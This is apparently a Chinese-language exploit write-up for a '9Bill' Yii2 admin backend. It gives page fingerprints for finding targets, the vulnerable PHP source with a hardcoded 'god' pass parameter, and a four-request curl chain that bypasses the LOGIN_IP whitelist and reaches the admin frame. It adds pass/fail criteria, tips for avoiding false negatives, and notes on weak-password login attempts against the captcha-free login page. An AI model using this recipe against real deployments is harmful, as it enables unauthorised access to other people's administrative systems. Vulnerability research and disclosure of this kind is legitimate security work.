# 9Bill（Yii2）后台：GET /index/ps?pass=god 硬编码口令写 session['pass']=1 → 绕过 LOGIN_IP 白名单

## 0. 指纹 / 适用面
- Yii2 应用，路由前缀 `/index/<action>`；后台登录页 `/index/login`，后台主框架 `/index/main-index`。
- 页面特征：`<title>登陆</title>`、`<h1 class="logo-name">9Bill</h1>`、`<title>9Bill系统</title>`；登录表单 `action="/index/login"`，字段 `LoginForm[username]` / `LoginForm[password]`，带 `csrf-param` / `_csrf`。
- 对外伪装：**不带 pass 会话**时 `/index/login`、`/index/index` 一律 `302 → https://www.baidu.com/`（0B）。第一眼像"站点跳转/下线"，不要据此判死。

## 1. 前置条件
- 目标可达。本实例 `curl -sS -k --http1.1` 直连稳定 200；走 mitm 代理或强制 HTTP/2 易 TLS EOF / 响应被改写（典型假阴性）。
- 无需账号、Cookie、Referer、验证码。

## 2. 源码依据（controllers/IndexController.php）
`actionPs()`（约 1764–1776 行）：
```php
public function actionPs()
{
    if(isset($_REQUEST['pass']) && $_REQUEST['pass'] == 'god'){
        $session = \yii::$app->session;
        $session->open();
        $session['pass'] = 1;
        echo "OK";
    }else{ echo "FAIL"; }
    exit;
}
```
`actionLogin()`（约 1781–1800 行）与 `actionIndex()`（约 106–121 行）是同一套：
```php
if(\yii::$app->session->get('pass') == 1){ $ip = '------'; } else { $ip = $_SERVER['REMOTE_ADDR']; }
$ip_arr = explode(',', Configuration::getConfiguration('LOGIN_IP'));
if(!in_array($ip, $ip_arr)){ header('location: https://www.baidu.com'); exit; }
else { /* 渲染登录页 / 进入后台 */ }
```
⇒ 一旦 `session['pass']=1`，用于白名单比对的 `$ip` 被替换成字面量 `'------'`，不再反映真实来源地址；只要 `LOGIN_IP` 列表里存在 `'------'`（本实例成立，典型是未配置时的占位值），`in_array` 命中即整体放行。

## 3. 复现（四发闭环）
```bash
T=https://<target>
# ① 写入 pass 会话：期望 200 / 正文恰好 "OK" / Set-Cookie: PHPSESSID=...
curl -sS -k --http1.1 --noproxy '*' -c cj.txt -D h1.txt "$T/index/ps?pass=god"

# ② 阴性对照（不带 Cookie 罐）：期望 302 → https://www.baidu.com/，size=0
curl -sS -k --http1.1 --noproxy '*' -o /dev/null -D - "$T/index/login"

# ③ 带 pass 会话：期望 200 + 完整登录表单（不再跳 baidu）
curl -sS -k --http1.1 --noproxy '*' -b cj.txt "$T/index/login" | head -40

# ④ 后台路由可达性：期望 200 + 后台主框架页（page-title=9Bill系统）
curl -sS -k --http1.1 --noproxy '*' -b cj.txt -o m.html -w '%{http_code} %{size_download}\n' "$T/index/main-index"
```

## 4. 判据（缺一不可）
| 观察 | 结论 |
|---|---|
| `/index/ps?pass=god` → 200 + 正文 `OK` + 下发 PHPSESSID | 服务端会话已写入（可进一步用任意读文件原语回读 `sess_<id>`，内容形如 `__flash|a:0:{}pass|i:1;`） |
| 无 Cookie `/index/login` → 302 `https://www.baidu.com/`，0B | 白名单 + 伪装在位（阴性对照） |
| 带 pass Cookie `/index/login` → 200 + 登录表单 | **白名单已被绕过**（真假分叉成立） |
| 带 pass Cookie `/index/index` → 302 → `/index/login`（不再是 baidu） | 已进入应用路由，暴露面不止登录页 |
| 带 pass Cookie `/index/main-index` → 200 后台主框架 | 后台功能面可达 |

## 5. 失败 / 假阴性常见原因
1. 走了代理或 HTTP/2：先退回 `curl -k --http1.1 --noproxy '*'` 复测，再下结论。
2. 带 pass 会话仍 302→baidu：该实例 `LOGIN_IP` 不含 `'------'`（已配置真实白名单），本条不成立，换面。
3. 只看首页 302 就判"站点不可用"：必须做 ②③ 的 A/B 分叉。
4. `pass` 参数用 POST 也行（源码取 `$_REQUEST`），但 GET 最省事；`pass` 值大小写/多值均按 `==` 宽松比较，实测 `god` 命中。
5. 会话未带上：`-c`/`-b` 必须同一个 Cookie 罐。

## 6. 影响与边界（如实）
- 已证：匿名一条无参数 GET 即可把只允许 LOGIN_IP 白名单访问的管理后台完整暴露到公网，且登录页 **无 captcha 规则**（LoginForm 无验证码校验），可做口令尝试；同一 pass 会话可直达 `/index/main-index` 等后台路由。
- 未证：本轮口令尝试 ≤3 组（阴性对照 + admin/123456、admin/admin），均回 200 且正文含 `Incorrect username or password.`，未取得后台会话，**未读取任何后台数据**。若后续命中口令，才可升级为后台控制权。
- 定级 high：认证/网络层控制被单请求绕过；实际数据影响取决于后台口令强度。